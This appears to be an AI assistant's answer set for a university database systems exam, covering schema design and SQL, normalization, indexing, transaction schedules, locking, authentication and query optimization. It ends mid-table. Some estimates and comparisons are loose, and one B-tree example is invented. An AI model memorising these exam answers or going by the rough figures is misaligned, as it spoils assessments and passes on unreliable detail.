I'll answer all the questions from the document systematically.

# GROUP C QUESTIONS (10 marks each)

## Q1. NHL Database Design

**A) ER Diagram Components:**
- **Entities:** Team, Player, Game, InjuryRecord, Coach
- **Relationships:** 
  - Team PLAYS Game (with roles: host/guest)
  - Player BELONGS_TO Team
  - Player HAS InjuryRecord
  - Player IS_CAPTAIN_OF Team
  - Team HAS Coach

**B) Tables and Fields:**

1. **Team Table:**
   - team_id (PK)
   - team_name
   - city
   - coach_id (FK)
   - captain_id (FK)

2. **Player Table:**
   - player_id (PK)
   - player_name
   - position
   - skill_level
   - team_id (FK)

3. **Game Table:**
   - game_id (PK)
   - host_team_id (FK)
   - guest_team_id (FK)
   - game_date
   - host_score
   - guest_score

4. **InjuryRecord Table:**
   - injury_id (PK)
   - player_id (FK)
   - injury_date
   - injury_description
   - recovery_date

5. **Coach Table:**
   - coach_id (PK)
   - coach_name
   - experience

**C) Normalization:**

After applying 1NF, 2NF, 3NF, and BCNF:
- All tables are already in BCNF
- No partial dependencies
- No transitive dependencies
- No multi-valued attributes

**D) Create Database:**

```sql
CREATE DATABASE NHL_DB;
USE NHL_DB;

CREATE TABLE Coach (
    coach_id INT PRIMARY KEY,
    coach_name VARCHAR(100),
    experience INT
);

CREATE TABLE Team (
    team_id INT PRIMARY KEY,
    team_name VARCHAR(100),
    city VARCHAR(100),
    coach_id INT,
    captain_id INT,
    FOREIGN KEY (coach_id) REFERENCES Coach(coach_id)
);

CREATE TABLE Player (
    player_id INT PRIMARY KEY,
    player_name VARCHAR(100),
    position VARCHAR(50),
    skill_level INT,
    team_id INT,
    FOREIGN KEY (team_id) REFERENCES Team(team_id)
);

ALTER TABLE Team ADD FOREIGN KEY (captain_id) REFERENCES Player(player_id);

CREATE TABLE Game (
    game_id INT PRIMARY KEY,
    host_team_id INT,
    guest_team_id INT,
    game_date DATE,
    host_score INT,
    guest_score INT,
    FOREIGN KEY (host_team_id) REFERENCES Team(team_id),
    FOREIGN KEY (guest_team_id) REFERENCES Team(team_id)
);

CREATE TABLE InjuryRecord (
    injury_id INT PRIMARY KEY,
    player_id INT,
    injury_date DATE,
    injury_description TEXT,
    recovery_date DATE,
    FOREIGN KEY (player_id) REFERENCES Player(player_id)
);
```

**E) Space Required for Game Table:**

Assuming:
- game_id (INT): 4 bytes
- host_team_id (INT): 4 bytes
- guest_team_id (INT): 4 bytes
- game_date (DATE): 3 bytes
- host_score (INT): 4 bytes
- guest_score (INT): 4 bytes

**Total per record:** 23 bytes + overhead (pointers, null indicators) ≈ 30-35 bytes per record

For 1000 games: approximately 30-35 KB (excluding indexes)

---

## Q2. General ER Modeling Steps

**Identify Entities:**
- Look for nouns in requirements (e.g., Team, Player, Game)
- Entities should represent things with independent existence

**Identify Relationships:**
- Look for verbs connecting entities (e.g., plays, belongs to, has)
- Determine relationship types (1:1, 1:N, M:N)

**Draw Initial ERD:**
- Represent entities as rectangles
- Represent relationships as diamonds
- Connect them with lines

**Identify Cardinalities:**
- Determine minimum and maximum participation
- Mark as (min, max) on relationship lines
- Common notations: 1:1, 1:N, M:N

**Define Primary Keys:**
- Identify unique identifiers for each entity
- Underline primary keys in ERD
- Ensure uniqueness and non-nullability

**Draw Key-Based ERD:**
- Include primary keys in entity boxes
- Show foreign keys for relationships
- Indicate referential integrity constraints

---

## Q3. TIU Database Queries

**Using JOIN:**
```sql
SELECT s.student_id, s.student_name
FROM Student s
JOIN Department d ON s.dept_id = d.dept_id
JOIN Section sec ON s.sec_id = sec.sec_id
JOIN Status st ON s.status_id = st.status_id
WHERE d.dept_name = 'CSE'
  AND sec.sec_name IN ('CSE3A', 'CSE3B', 'CSE3C', 'CSE3D', 'CSE3E')
  AND st.status_desc = 'Completed';
```

**Using Sub-Selects:**
```sql
SELECT student_id, student_name
FROM Student
WHERE dept_id = (SELECT dept_id FROM Department WHERE dept_name = 'CSE')
  AND sec_id IN (SELECT sec_id FROM Section 
                 WHERE sec_name IN ('CSE3A', 'CSE3B', 'CSE3C', 'CSE3D', 'CSE3E'))
  AND status_id = (SELECT status_id FROM Status WHERE status_desc = 'Completed');
```

**Modified Structure for Better Performance:**

Create composite indexes:
```sql
CREATE INDEX idx_student_composite ON Student(dept_id, sec_id, status_id);
CREATE INDEX idx_dept_name ON Department(dept_name);
CREATE INDEX idx_section_name ON Section(sec_name);
CREATE INDEX idx_status_desc ON Status(status_desc);
```

**Optimized Query with JOIN:**
```sql
SELECT s.student_id, s.student_name
FROM Student s
INNER JOIN Department d ON s.dept_id = d.dept_id
INNER JOIN Section sec ON s.sec_id = sec.sec_id
INNER JOIN Status st ON s.status_id = st.status_id
WHERE d.dept_name = 'CSE'
  AND sec.sec_name IN ('CSE3A', 'CSE3B', 'CSE3C', 'CSE3D', 'CSE3E')
  AND st.status_desc = 'Completed';
```

**Database Access Count Comparison:**

*Sub-select approach:*
- Access Department table: 5 records → 1 access
- Access Section table: 15 records → 5 accesses
- Access Status table: 5 records → 1 access
- Access Student table: 1000 records → 80 matches
- **Total: ~87 accesses**

*JOIN approach with indexes:*
- Index lookup on Department: 1 access
- Index lookup on Section: 5 accesses
- Index lookup on Status: 1 access
- Student table scan with composite index: 80 accesses
- **Total: ~87 accesses, but more efficient with indexes**

JOIN is generally better with proper indexing.

---

## Q4. Differences (Any 2)

**a) OODBMS vs RDBMS:**

| Feature | OODBMS | RDBMS |
|---------|---------|--------|
| Data Model | Object-oriented (objects, classes, inheritance) | Relational (tables, rows, columns) |
| Data Storage | Objects with methods and attributes | Tables with structured data |
| Relationships | Object references and pointers | Foreign keys and joins |
| Query Language | OQL (Object Query Language) | SQL |
| Complex Data | Handles complex data types naturally | Requires normalization |
| Performance | Better for complex objects | Better for simple queries |
| Inheritance | Supports inheritance | No inheritance support |
| Examples | db4o, ObjectDB | MySQL, Oracle, PostgreSQL |

**b) ORDBMS vs RDBMS:**

| Feature | ORDBMS | RDBMS |
|---------|---------|--------|
| Data Types | User-defined types, complex types | Basic data types only |
| Objects | Supports object features | Purely relational |
| Inheritance | Table inheritance supported | No inheritance |
| Methods | Can store methods with data | Data only, no methods |
| Multimedia | Better for multimedia data | Limited multimedia support |
| Complexity | More complex | Simpler model |
| Standards | SQL:1999, SQL:2003 | SQL-92 |
| Examples | PostgreSQL, Oracle | Traditional MySQL, SQL Server |

---

## Q5. Short Notes (Any 2)

**a) DBMS Architecture:**

DBMS architecture defines the design and structure of a database system. There are three main types:

**1. Single-Tier Architecture:**
- Database and application reside on the same machine
- Used for local applications
- Simple but limited scalability

**2. Two-Tier Architecture (Client-Server):**
- Client layer: User interface and application logic
- Server layer: Database server
- Direct communication between client and database
- Better than single-tier but limited scalability

**3. Three-Tier Architecture:**
- **Presentation Layer:** User interface
- **Application Layer:** Business logic and processing
- **Database Layer:** Data storage and management
- Better security, scalability, and maintainability
- Most widely used in enterprise applications

**Components:**
- Query Processor
- Storage Manager
- Transaction Manager
- Buffer Manager
- File Manager

**b) Distributed Database:**

A distributed database is a collection of multiple interconnected databases spread across different locations, connected via a network, appearing as a single logical database to users.

**Characteristics:**
- Data distributed across multiple sites
- Each site has its own DBMS
- Sites connected through network
- Transparent to users

**Types:**
- **Homogeneous:** Same DBMS at all sites
- **Heterogeneous:** Different DBMS at different sites

**Advantages:**
- Improved reliability and availability
- Better performance through parallel processing
- Local autonomy
- Scalability
- Reduced communication costs

**Challenges:**
- Complexity in design
- Security concerns
- Difficult synchronization
- Higher maintenance cost
- Concurrency control complexity

**Techniques:**
- Replication: Copying data to multiple sites
- Fragmentation: Dividing data across sites
  - Horizontal fragmentation
  - Vertical fragmentation
  - Hybrid fragmentation

---

## Q6. Types of Indexing

**Types of Indexing:**

**1. Primary Index:**
- Created on primary key
- Ordered file with unique keys
- One entry per block (sparse)

**2. Secondary Index:**
- Created on non-key fields
- Dense index required
- Multiple entries can point to same value

**3. Clustering Index:**
- Created on ordered non-key field
- Groups similar records together
- One entry per distinct value

**4. Dense Index:**
- Index entry for every search key value
- Larger index file
- Faster search

**5. Sparse Index:**
- Index entries for some search key values
- Smaller index file
- Slower search but space-efficient

**6. Multilevel Index:**
- Index on index
- Reduces search time
- B-tree, B+ tree implementations

**Comparison: Sparse vs Dense Index:**

| Feature | Sparse Index | Dense Index |
|---------|--------------|-------------|
| Entries | One per block | One per record |
| Size | Smaller | Larger |
| Search Speed | Slower | Faster |
| Space | Space-efficient | Space-intensive |
| Requirement | Requires ordered file | Works with any file |
| Maintenance | Easier to maintain | More maintenance |
| Usage | Primary index | Secondary index |
| Memory | Less memory needed | More memory needed |
| Update Cost | Lower | Higher |
| Best For | Large stable databases | Frequently queried databases |

---

## Q7. B-Tree Traversal for 120

Without the specific B-Tree diagram, I'll explain the general process:

**Traversal Steps:**
1. Start at root node
2. Compare 120 with keys in root
3. Follow appropriate child pointer based on comparison
4. Repeat at each level until found or reach leaf

**Example Process:**
- Root: [50, 100, 150] → 120 > 100 and 120 < 150 → Go to middle-right child
- Level 2: [110, 130] → 120 > 110 and 120 < 130 → Go to middle child
- Level 3: [115, 120, 125] → 120 found

**Advantages:**
- Logarithmic search time: O(log n)
- Balanced tree structure
- Efficient for disk-based storage
- Minimizes disk I/O operations
- Self-balancing
- Good for range queries
- Supports sequential access

**Disadvantages:**
- Complex insertion and deletion
- Overhead in maintaining balance
- Not optimal for in-memory operations
- Requires more space than binary tree
- Complex implementation
- May underflow or overflow requiring splits/merges

---

## Q8. Types of Schedules in Transaction Processing

**1. Serial Schedule:**
- Transactions execute one after another
- No interleaving
- Always consistent
- Poor performance
- Example: T1 → T2 → T3

**2. Non-Serial Schedule:**
- Transactions execute with interleaving
- Better performance
- May cause inconsistency
- Example: T1-op1, T2-op1, T1-op2, T2-op2

**3. Serializable Schedule:**
- Non-serial but equivalent to some serial schedule
- Maintains consistency
- Good performance
- Two types:
  - **Conflict Serializable:** Can be converted to serial by swapping non-conflicting operations
  - **View Serializable:** Produces same final state as serial schedule

**4. Recoverable Schedule:**
- If T1 reads data written by T2, T1 commits after T2
- Prevents cascading rollback issues
- Ensures durability

**5. Cascadeless Schedule:**
- Transaction reads only committed data
- Avoids cascading rollbacks
- Stricter than recoverable

**6. Strict Schedule:**
- Neither reads nor writes data written by uncommitted transaction
- Most restrictive
- Easiest recovery

**Comparison:**

| Schedule Type | Consistency | Performance | Complexity |
|--------------|-------------|-------------|------------|
| Serial | Guaranteed | Poor | Simple |
| Non-Serial | Not guaranteed | Good | Complex |
| Serializable | Guaranteed | Good | Medium |
| Recoverable | Guaranteed | Good | Medium |
| Cascadeless | Guaranteed | Good | Medium |
| Strict | Guaranteed | Moderate | Simple |

---

## Q9. Dirty Read Problem & 2-Phase Locking

**Dirty Read Problem:**

A dirty read occurs when a transaction reads data written by another uncommitted transaction.

**Example:**
```
T1: Begin
T1: Read(A)  // A = 100
T1: A = A - 50  // A = 50
T1: Write(A)
T2: Begin
T2: Read(A)  // Reads 50 (dirty data)
T1: Rollback  // A returns to 100
T2: A = A + 30  // Uses dirty value 50
T2: Write(A)  // Writes 80 (incorrect)
T2: Commit
```

Final value: A = 80 (should be 130)

**Resolution using 2-Phase Locking Protocol:**

**Two-Phase Locking (2PL) has two phases:**

**Phase 1: Growing Phase**
- Transaction acquires all locks
- Cannot release any lock
- Locks are obtained before accessing data

**Phase 2: Shrinking Phase**
- Transaction releases locks
- Cannot acquire new locks
- Begins after first lock release

**How 2PL Prevents Dirty Reads:**

```
T1: Begin
T1: Lock-X(A)  // Exclusive lock on A
T1: Read(A)
T1: A = A - 50
T1: Write(A)
T2: Begin
T2: Lock-X(A)  // BLOCKED - T1 holds lock
// T2 waits...
T1: Commit
T1: Unlock(A)
T2: Lock-X(A)  // Now granted
T2: Read(A)  // Reads committed value
T2: A = A + 30
T2: Write(A)
T2: Commit
T2: Unlock(A)
```

**Types of 2PL:**
- **Basic 2PL:** Follows growing and shrinking phases
- **Conservative 2PL:** Acquires all locks at start
- **Strict 2PL:** Holds exclusive locks until commit/abort
- **Rigorous 2PL:** Holds all locks until commit/abort

**Strict 2PL** is most effective against dirty reads.

---

## Q10. Authentication Types, Benefits, and Working

**Types of Authentication:**

**1. Knowledge-Based (Something You Know):**
- Passwords
- PINs
- Security questions
- Passphrases

**2. Possession-Based (Something You Have):**
- Smart cards
- Security tokens
- Mobile devices
- OTP devices
- Key fobs

**3. Inherence-Based (Something You Are):**
- Biometrics:
  - Fingerprint
  - Facial recognition
  - Iris scan
  - Voice recognition
  - Retina scan

**4. Location-Based (Somewhere You Are):**
- GPS location
- IP address
- Network location

**5. Behavior-Based (Something You Do):**
- Typing patterns
- Mouse movements
- Signature dynamics

**6. Multi-Factor Authentication (MFA):**
- Combines 2+ types
- 2FA: Two factors
- 3FA: Three factors

**Benefits of Authentication:**

1. **Security Enhancement:**
   - Prevents unauthorized access
   - Protects sensitive data
   - Ensures data integrity

2. **Accountability:**
   - Tracks user actions
   - Audit trail creation
   - Non-repudiation

3. **Access Control:**
   - Restricts resource access
   - Role-based permissions
   - Principle of least privilege

4. **Compliance:**
   - Meets regulatory requirements
   - GDPR, HIPAA, PCI-DSS compliance

5. **Trust Building:**
   - User confidence
   - Brand reputation
   - Customer trust

6. **Fraud Prevention:**
   - Reduces identity theft
   - Prevents impersonation
   - Minimizes data breaches

**How Authentication Works:**

**Basic Process:**
1. **Identification:** User claims identity (username)
2. **Credential Submission:** User provides proof (password)
3. **Verification:** System validates credentials
4. **Authorization:** System grants appropriate access

**Detailed Steps:**

**1. Registration Phase:**
- User creates account
- Credentials stored (hashed for passwords)
- Profile established

**2. Authentication Request:**
- User enters credentials
- System receives authentication request

**3. Credential Verification:**
```
For passwords:
- User enters password
- System hashes input
- Compares with stored hash
- Match = authenticated

For biometrics:
- Sensor captures biometric data
- Converts to digital template
- Compares with stored template
- Similarity score > threshold = authenticated

For tokens:
- User presents token
- System validates token
- Checks expiration and validity
- Valid token = authenticated
```

**4. Session Creation:**
- Authentication successful
- Session token generated
- User granted access
- Session timeout set

**5. Continuous Monitoring:**
- Activity logging
- Anomaly detection
- Re-authentication if needed

**Example: Multi-Factor Authentication Flow:**
1. User enters username/password (Factor 1)
2. System validates credentials
3. System sends OTP to registered mobile (Factor 2)
4. User enters OTP
5. System verifies OTP
6. Both factors valid → Access granted

---

# 5 MARKS QUESTIONS

## Q1. Hierarchical vs Network Model

**Hierarchical Model:**
- Tree-like structure
- Parent-child relationships
- One-to-many only
- Single parent per child
- Root node at top
- Example: IMS (IBM)

**Network Model:**
- Graph structure
- Owner-member relationships
- Many-to-many supported
- Multiple parents allowed
- More flexible
- Example: IDMS

**Detailed Comparison:**

| Feature | Hierarchical Model | Network Model |
|---------|-------------------|---------------|
| Structure | Tree | Graph |
| Relationships | 1:N only | 1:1, 1:N, M:N |
| Parents | Single parent | Multiple parents |
| Flexibility | Rigid | More flexible |
| Redundancy | Higher (data duplication) | Lower |
| Complexity | Simpler | More complex |
| Navigation | Top-down only | Any direction |
| Data Independence | Poor | Better |
| Query Language | DL/I | Network DML |
| Implementation | Easier | Harder |
| Performance | Faster for hierarchy | Slower |
| Maintenance | Difficult | More difficult |
| Example | File system | Transportation network |

---

## Q2. Network Model

**Main Advantages:**

1. **Flexibility:** Supports complex relationships including many-to-many
2. **Reduced Redundancy:** Links instead of duplication
3. **Performance:** Fast data access through pointers
4. **Data Integrity:** Built-in referential integrity
5. **Multiple Paths:** Multiple access paths to data
6. **Standards:** CODASYL standards

**How Network Model Handles Data Integrity:**

1. **Set Membership:** Enforces valid owner-member relationships
2. **Insertion Rules:**
   - Automatic: System inserts member
   - Manual: User explicitly inserts
   - Mandatory: Must connect to owner
   
3. **Retention Rules:**
   - Fixed: Cannot disconnect from owner
   - Mandatory: Must remain connected
   - Optional: Can disconnect
   
4. **Deletion Rules:**
   - Cascades: Delete members with owner
   - Restricted: Cannot delete if members exist
   - Nullify: Remove connection only

**Scenarios Where Network Model is Particularly Useful:**

1. **Bill of Materials:** Manufacturing parts with multiple suppliers
2. **Transportation Networks:** Multiple routes between cities
3. **Course Registration:** Students taking multiple courses, courses having multiple students
4. **Project Management:** Employees working on multiple projects
5. **Social Networks:** Users with multiple connections

---

## Q3. Normalization Steps

**1st Normal Form (1NF):**
- Eliminate repeating groups
- Each cell contains atomic (single) value
- Each column has unique name
- Order doesn't matter

**Example:**
```
Before 1NF:
Student | Courses
John    | Math, Physics, Chemistry

After 1NF:
Student | Course
John    | Math
John    | Physics
John    | Chemistry
```

**2nd Normal Form (2NF):**
- Must be in 1NF
- No partial dependencies
- Every non-key attribute fully depends on entire primary key

**Example:**
```
Before 2NF:
StudentID | CourseID | StudentName | CourseName
(Composite key: StudentID, CourseID)
Problem: StudentName depends only on StudentID

After 2NF:
Student: StudentID | StudentName
Enrollment: StudentID | CourseID
Course: CourseID | CourseName
```

**3rd Normal Form (3NF):**
- Must be in 2NF
- No transitive dependencies
- Non-key attributes depend only on primary key

**Example:**
```
Before 3NF:
StudentID | DeptID | DeptName
Problem: DeptName depends on DeptID (transitive)

After 3NF:
Student: StudentID | DeptID
Department: DeptID | DeptName
```

**Boyce-Codd Normal Form (BCNF):**
- Stricter version of 3NF
- Every determinant must be a candidate key
- Handles anomalies 3NF misses

**4th Normal Form (4NF):**
- Must be in BCNF
- No multi-valued dependencies
- One fact per table

**5th Normal Form (5NF):**
- Must be in 4NF
- No join dependencies
- Cannot be decomposed further without loss

---

## Q4. Relational Data Models

**1. Flat File Model:**
- Single table
- All data in one place
- Simple but inefficient
- High redundancy

**2. Relational Model:**
- Data in tables (relations)
- Rows (tuples) and columns (attributes)
- Keys establish relationships
- SQL-based

**3. Entity-Relationship Model:**
- Entities and relationships
- Used for database design
- Converts to relational model
- Visual representation

**4. Object-Relational Model:**
- Combines relational and object-oriented
- Supports complex data types
- User-defined types
- Inheritance support

**5. Multi-dimensional Model:**
- Data warehousing
- OLAP cubes
- Dimensions and measures
- Star/snowflake schema

**6. Hierarchical Model:**
- Tree structure
- Parent-child relationships
- One-to-many only

**7. Network Model:**
- Graph structure
- Many-to-many relationships
- Pointer-based

---

## Q5. Fundamental Operations in Relational Algebra

**1. Select (σ):**
- Selects rows based on condition
- Notation: σ<sub>condition</sub>(Relation)
- Example: σ<sub>age>25</sub>(Employee)

**2. Project (π):**
- Selects columns
- Removes duplicates
- Notation: π<sub>attributes</sub>(Relation)
- Example: π<sub>name,salary</sub>(Employee)

**3. Union (∪):**
- Combines tuples from two relations
- Relations must be union-compatible
- Notation: R ∪ S
- Removes duplicates

**4. Set Difference (−):**
- Tuples in R but not in S
- Notation: R − S
- Union-compatible required

**5. Cartesian Product (×):**
- All possible combinations
- Notation: R × S
- If R has m tuples, S has n tuples → Result has m×n tuples

**6. Rename (ρ):**
- Renames relation or attributes
- Notation: ρ<sub>new_name</sub>(Relation)

**Additional Operations (Derived):**

**7. Intersection (∩):**
- Common tuples in both relations
- R ∩ S = R − (R − S)

**8. Join (⋈):**
- Combines related tuples
- Natural Join: R ⋈ S
- Theta Join: R ⋈<sub>condition</sub> S
- Equi Join: Join with equality condition

**9. Division (÷):**
- Finds tuples in R that match all tuples in S
- Used for "for all" queries
- Notation: R ÷ S

**Examples:**
```
Employee(ID, Name, DeptID, Salary)
Department(DeptID, DeptName)

1. Select: σ<sub>Salary>50000</sub>(Employee)
2. Project: π<sub>Name,Salary</sub>(Employee)
3. Join: Employee ⋈ Department
4. Union: Engineers ∪ Managers
```

---

## Q6. Open-Source vs Commercial Databases

| Feature | Open-Source | Commercial |
|---------|-------------|------------|
| **Cost** | Free | Licensing fees |
| **Source Code** | Available | Proprietary |
| **Support** | Community | Vendor support |
| **Customization** | Full flexibility | Limited |
| **Updates** | Community-driven | Vendor-driven |
| **Scalability** | Good | Excellent |
| **Security** | Community patches | Dedicated team |
| **Documentation** | Variable | Comprehensive |
| **Training** | Self/community | Vendor-provided |
| **Liability** | User responsibility | Vendor responsibility |
| **Examples** | MySQL, PostgreSQL | Oracle, SQL Server |

**Advantages of Open-Source:**
- No licensing costs
- Large community
- Rapid bug fixes
- Full control
- No vendor lock-in

**Advantages of Commercial:**
- Professional support
- Better tools
- Guaranteed updates
- Legal accountability
- Enterprise features

---

## Q7. Database Backup and Recovery Techniques

**Backup Techniques:**

**1. Full Backup:**
- Complete database copy
- Time-consuming
- Simple recovery
- High storage requirement

**2. Incremental Backup:**
- Only changes since last backup
- Fast backup
- Complex recovery
- Low storage

**3. Differential Backup:**
- Changes since last full backup
- Moderate speed
- Simpler than incremental
- Moderate storage

**4. Mirror Backup:**
- Exact replica
- Real-time sync
- High availability
- Expensive

**Recovery Techniques:**

**1. Log-Based Recovery:**
- Uses transaction logs
- REDO and UNDO operations
- Point-in-time recovery

**2. Shadow Paging:**
- Two page tables (current, shadow)
- Atomic updates
- No log needed
- Simple but expensive

**3. Checkpoint Recovery:**
- Periodic checkpoints
- Reduces recovery time
- Logs between checkpoints

**4. Deferred Update:**
- Changes logged but not applied
- Applied at commit
- Easy rollback

**5. Immediate Update:**
- Changes applied immediately
- Logged for undo
- Faster commits

**6. ARIES (Algorithm for Recovery and Isolation Exploiting Semantics):**
- Industry standard
- Three phases: Analysis, Redo, Undo
- Write-ahead logging

---

## Q8. Relational Database Design Process

**Step 1: Requirements Analysis**
- Gather user requirements
- Identify data needs
- Define scope
- Document functional requirements

**Step 2: Conceptual Design**
- Create ER diagram
- Identify entities
- Define relationships
- Determine attributes
- Specify cardinalities

**Step 3: Logical Design**
- Convert ER to relational schema
- Define tables
- Identify primary keys
- Establish foreign keys
- Apply normalization (1NF → BCNF)

**Step 4: Schema Refinement**
- Analyze functional dependencies
- Eliminate redundancy
- Ensure no anomalies
- Check normal forms

**Step 5: Physical Design**
- Choose storage structures
- Design indexes
- Partition tables
- Plan file organization
- Optimize for performance

**Step 6: Security Design**
- Define user roles
- Set permissions
- Implement access control
- Plan encryption

**Step 7: Implementation**
- Create database
- Create tables
- Define constraints
- Implement triggers
- Load initial data

**Step 8: Testing**
- Test queries
- Validate constraints
- Check performance
- Verify security

**Step 9: Deployment**
- Move to production
- User training
- Documentation

**Step 10: Maintenance**
- Monitor performance
- Backup regularly
- Update as needed
- Optimize queries

---

## Q9. Lossless Design

**Advantages:**

1. **Data Preservation:** No information lost during decomposition
2. **Accurate Reconstruction:** Original relation can be recreated
3. **Eliminates Redundancy:** Reduces data duplication
4. **Prevents Anomalies:** Avoids update, insert, delete anomalies
5. **Maintains Dependencies:** Preserves functional dependencies
6. **Improves Consistency:** Ensures data integrity
7. **Better Query Performance:** Normalized tables are more efficient
8. **Easier Maintenance:** Simpler to update

**Disadvantages:**

1. **Complex Queries:** Requires multiple joins
2. **Performance Overhead:** Joins can be expensive
3. **More Tables:** Increases schema complexity
4. **Design Complexity:** Harder to understand
5. **Development Time:** Takes longer to implement
6. **Join Cost:** Multiple table access needed
7. **Storage Overhead:** Index overhead on multiple tables
8. **Application Complexity:** More complex application logic

**Example:**
```
Lossy Decomposition:
Student(StudentID, CourseID, Instructor)
→ R1(StudentID, CourseID)
→ R2(CourseID, Instructor)

When joined back: May produce spurious tuples

Lossless Decomposition:
Include common attribute that's a key in one relation
```

---

## Q10. Parsing and Translation

**Parsing:**

Process of analyzing query syntax and semantics to create an internal representation.

**Steps:**

1. **Lexical Analysis:**
   - Breaks query into tokens
   - Identifies keywords, operators, identifiers
   - Example: SELECT, FROM, WHERE

2. **Syntax Analysis:**
   - Checks grammatical correctness
   - Uses SQL grammar rules
   - Creates parse tree

3. **Semantic Analysis:**
   - Validates meaning
   - Checks table/column existence
   - Verifies data types
   - - Resolves ambiguities

**Translation:**

Process of converting parsed query into internal form (usually relational algebra).

**Steps:**

1. **Parse Tree to Relational Algebra:**
```sql
SELECT name FROM Employee WHERE salary > 50000

Translates to:
π<sub>name</sub>(σ<sub>salary>50000</sub>(Employee))
```

2. **Query Optimization:**
   - Generates execution plans
   - Selects efficient plan
   - Considers indexes, statistics

3. **Code Generation:**
   - Converts to executable code
   - Database-specific operations
   - Physical operators

**Example:**
```
SQL: SELECT E.name, D.dept_name
     FROM Employee E, Department D
     WHERE E.dept_id = D.dept_id AND E.salary > 60000

Parse → Validate → Translate to:
π<sub>name,dept_name</sub>(σ<sub>salary>60000</sub>(Employee ⋈ Department))
```

---

## Q11. Query Evaluation and Optimization Example

**Given Query:**
```sql
SELECT lastname, firstname
FROM employee
WHERE salary > (SELECT MAX(salary)
                FROM employee
                WHERE deptname = 'CSE');
```

**Query Evaluation Process:**

**Step 1: Parse Query**
- Outer query: Retrieve lastname, firstname
- Inner query: Find max salary in CSE dept
- Condition: salary > max(CSE salary)

**Step 2: Execution Plans**

**Plan 1: Nested Query Approach**
```
1. Execute subquery:
   - Scan employee table
   - Filter deptname = 'CSE'
   - Find MAX(salary) → Result: X
2. Execute outer query:
   - Scan employee table
   - Filter salary > X
   - Project lastname, firstname
```

**Plan 2: Join Approach**
```
1. Create derived table with CSE max salary
2. Cross join with employee
3. Filter and project
```

**Step 3: Optimization Techniques**

**1. Subquery Optimization:**
- Execute subquery once, cache result
- Cost: O(n) for subquery + O(n) for outer = O(2n)

**2. Index Usage:**
- Index on deptname: Faster filtering
- Index on salary: Faster comparison

**3. Statistics-Based:**
- If CSE has few employees, subquery is cheap
- If result set is small, outer query is efficient

**Step 4: Cost Estimation**

Assuming:
- Total employees: 10,000
- CSE employees: 500
- Employees with salary > max(CSE): 100

**Without Index:**
- Subquery: Scan 10,000 rows
- Outer query: Scan 10,000 rows
- Total: 20,000 row accesses

**With Index on deptname:**
- Subquery: Scan 500 rows (indexed)
- MAX operation: O(500)
- Outer query: Scan 10,000 rows
- Total: ~10,500 row accesses

**With Index on both:**
- Subquery: Index seek + scan 500 rows
- Outer query: Index range scan
- Total: ~600 row accesses

**Optimization Strategies Applied:**

1. **Predicate Pushdown:** Filter early
2. **Index Selection:** Use appropriate indexes
3. **Subquery Caching:** Execute once
4. **Selectivity Estimation:** Choose efficient plan

**Final Optimized Plan:**
```
1. Index seek on deptname = 'CSE'
2. Aggregate MAX(salary) on filtered set
3. Index range scan on salary > [result]
4. Project required columns
```

---

## Q12. Materialization vs Pipelined Evaluation

**Materialization:**

Intermediate results are written to disk before next operation.

**Characteristics:**
- Each operation completes fully
- Results stored temporarily
- Next operation reads from storage
- Blocking operation

**Advantages:**
- Simple implementation
- Reliable
- Can handle large intermediate results
- Easy debugging

**Disadvantages:**
- High I/O cost
- Disk space needed
- Slower
- Memory overhead

**Pipelined Evaluation:**

Results passed directly to next operation without materializing.

**Characteristics:**
- Operations execute simultaneously
- No intermediate storage
- Tuple streaming
- Non-blocking

**Advantages:**
- Faster execution
- Lower I/O cost
- No disk space for intermediates
- Better memory utilization

**Disadvantages:**
- Complex implementation
- Not always possible (sort, aggregate)
- May cause blocking
- Harder to debug

**Comparison:**

| Feature | Materialization | Pipelined |
|---------|----------------|-----------|
| Speed | Slower | Faster |
| I/O | High | Low |
| Memory | Lower | Higher |
| Disk Space | Needed | Minimal |
| Implementation | Simple | Complex |
| Suitable For | Complex queries | Simple queries |
| Blocking | Yes | No (usually) |

**Example:**
```
Query: SELECT * FROM R WHERE R.a > 10 ORDER BY R.b

Materialization:
1. Scan R → Write temp1
2. Read temp1, filter → Write temp2
3. Read temp2, sort → Write result

Pipelined:
1. Scan R
2. → Filter on-the-fly
3. → Sort (must materialize)
4. → Output
```

---

## Q13. Query Optimization Techniques

**List of Techniques:**

1. Selection pushdown
2. Projection pushdown
3. Join ordering
4. Index selection
5. View materialization
6. Subquery optimization
7. Predicate pushdown
8. Common subexpression elimination
9. Parallel execution
10. Cost-based optimization

**Detailed Explanation: Join Ordering**

**Why Important:**
Join operations are expensive. Different orderings produce vastly different costs.

**Example:**
```
Tables:
R (100 rows)
S (1000 rows)
T (10,000 rows)

Query: R ⋈ S ⋈ T
```

**Option 1: (R ⋈ S) ⋈ T**
- R ⋈ S: 100 × 1000 = 100,000 comparisons
- Result (assume 500 rows) ⋈ T: 500 × 10,000 = 5,000,000
- **Total: 5,100,000 operations**

**Option 2: (R ⋈ T) ⋈ S**
- R ⋈ T: 100 × 10,000 = 1,000,000
- Result (assume 200 rows) ⋈ S: 200 × 1000 = 200,000
- **Total: 1,200,000 operations**

**Optimization Rules:**

1. **Smaller tables first**
2. **Consider selectivity:** Join with most selective conditions first
3. **Use statistics:** Table sizes, index availability
4. **Left-deep trees:** Preferred for pipelining

**Algorithms:**

**1. Dynamic Programming:**
- Optimal solution
- Tries all combinations
- Exponential time: O(2^n)
- Used for < 10 tables

**2. Greedy Approach:**
- Select best next join
- Polynomial time
- May not be optimal

**3. Genetic Algorithms:**
- Heuristic search
- Good for many tables
- Near-optimal solutions

**Factors Considered:**
- Table sizes
- Available indexes
- Join conditions
- Buffer size
- CPU/I/O costs

---

## Q14. Query Optimization Algorithms

**1. Rule-Based Optimization:**
- Uses heuristic rules
- Example rules:
  - Push selections down
  - Perform projections early
  - Combine selections
- Fast but not always optimal

**2. Cost-Based Optimization:**
- Estimates cost of each plan
- Selects minimum cost
- Uses statistics
- More accurate but slower

**3. Semantic Optimization:**
- Uses integrity constraints
- Simplifies queries
- Example: NOT NULL constraints

**4. Exhaustive Search:**
- Tries all possible plans
- Guaranteed optimal
- Exponential complexity
- Impractical for large queries

**5. Dynamic Programming:**
- Bottom-up approach
- Optimal for joins
- O(3^n) complexity
- Used by Oracle, SQL Server

**6. Greedy Algorithms:**
- Makes locally optimal choices
- Faster than DP
- May not be globally optimal
- Good for large queries

**7. Randomized Algorithms:**
- Genetic algorithms
- Simulated annealing
- Near-optimal solutions
- Used for very complex queries

**Comparison:**

| Algorithm | Time | Optimality | Use Case |
|-----------|------|------------|----------|
| Rule-Based | Fast | Not guaranteed | Simple queries |
